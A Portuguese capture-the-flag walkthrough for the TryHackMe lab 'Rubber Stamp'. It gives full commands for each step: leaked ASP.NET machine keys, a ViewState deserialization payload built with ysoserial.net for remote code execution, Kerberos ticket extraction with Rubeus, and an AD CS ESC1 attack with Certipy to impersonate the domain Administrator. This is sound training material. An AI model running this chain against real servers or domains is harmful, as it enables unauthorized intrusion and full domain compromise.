# Rubber Stamp

Guia da sala [Rubber Stamp](https://tryhackme.com/room/rubberstamp). O caminho combina exposição de chaves `machineKey`, desserialização de ViewState no IIS e abuso de um modelo de certificado AD CS vulnerável a ESC1. Use a Kali local conectada à VPN e inicie apenas a Lab Machine.

## 1. Reconhecimento

Enumere os serviços TCP e as rotas web. A aplicação expõe uma cópia de `global.asax` em `/global.asax.bak`. Leia o código para entender a condição que imprime dados de depuração em rotas `/legacy/`. Em `/legacy/RequestStatus.aspx?debug=true`, a página revela `validationKey` e `decryptionKey`. O erro de conversão também indica que falta um identificador numérico. Acrescente `id=1` e inspecione o formulário: `__VIEWSTATE` e `__VIEWSTATEGENERATOR` confirmam o uso de ASP.NET Web Forms.

```bash
nmap -Pn -sT -p 80,88,389,445,5985 <IP>
curl -s http://<IP>/global.asax.bak
curl -s 'http://<IP>/legacy/RequestStatus.aspx?debug=true&id=1'
```

## 2. ViewState e acesso inicial

Com as duas chaves expostas, gere um ViewState autenticado e criptografado para a página `/legacy/RequestStatus.aspx`. O `ysoserial.net` oferece o gadget `TextFormattingRunProperties`. Informe o caminho da página, a raiz da aplicação, `SHA1`, `AES` e as chaves observadas; use um comando de teste que faça uma requisição HTTP à sua máquina antes de tentar obter uma sessão. A geração desse gadget requer o .NET Framework no Windows; o Mono na Kali pode falhar por ausência das bibliotecas WPF. A Kali continua sendo a máquina de ataque e pode receber a conexão pela VPN.

```powershell
.\ysoserial.exe -p ViewState -g TextFormattingRunProperties `
  -c 'powershell -NoProfile -EncodedCommand <COMANDO_EM_UTF16LE_BASE64>' `
  --path='/legacy/RequestStatus.aspx' --apppath='/' `
  --validationalg='SHA1' --validationkey='<CHAVE_DE_VALIDACAO>' `
  --decryptionalg='AES' --decryptionkey='<CHAVE_DE_DECRIPTOGRAFIA>'
```

Envie o resultado como `__VIEWSTATE` em um `POST` para `/legacy/RequestStatus.aspx?id=1`, mantendo os demais campos ocultos do formulário. A resposta pode ser HTTP 500 **mesmo quando a carga executa**; confirme pelo efeito do comando ou pela conexão recebida. Uma vez no contexto `svc-iisweb`, encontre e leia a prova de usuário em `C:\Users\Public\user.txt`.

## 3. Enumerar AD CS

Obtenha um TGT da sessão atual com `Rubeus.exe tgtdeleg /nowrap`. Converta o ticket Base64 de `.kirbi` para `.ccache` na Kali e use-o no Certipy. Inspecione as permissões e extensões dos modelos, em vez de assumir que toda CA é vulnerável.

```bash
base64 -d svc-iisweb.b64 > svc-iisweb.kirbi
impacket-ticketConverter svc-iisweb.kirbi svc-iisweb.ccache
export KRB5CCNAME=$PWD/svc-iisweb.ccache
certipy-ad find -u 'svc-iisweb@rubberstamp.local' -k \
  -target srv01.rubberstamp.local -dc-host srv01.rubberstamp.local \
  -dc-ip <IP> -stdout
```

O modelo `PrivClientAuth` permite inscrição a `Domain Users`, autenticação de cliente e fornecimento do nome do sujeito pelo solicitante, sem aprovação ou assinatura adicional. Essa combinação caracteriza ESC1.

## 4. Certificado e prova final

Solicite um certificado com UPN de `Administrator` usando o modelo vulnerável. Autentique-se com o PFX e use o hash NT obtido para acessar o host por WinRM ou WMI. Leia a prova em `C:\Users\Administrator\Desktop\root.txt`.

```bash
certipy-ad req -u 'svc-iisweb@rubberstamp.local' -k \
  -target srv01.rubberstamp.local -dc-host srv01.rubberstamp.local \
  -dc-ip <IP> -ca rubberstamp-SRV01-CA -template PrivClientAuth \
  -upn Administrator@rubberstamp.local
certipy-ad auth -pfx administrator.pfx -dc-ip <IP>
```

Envie as duas provas na sala, confirme o progresso de 100% e encerre a Lab Machine. Remova tickets, PFX e cargas temporárias após a análise.

Respostas: `THM{...}`

[Voltar ao índice](README.md)
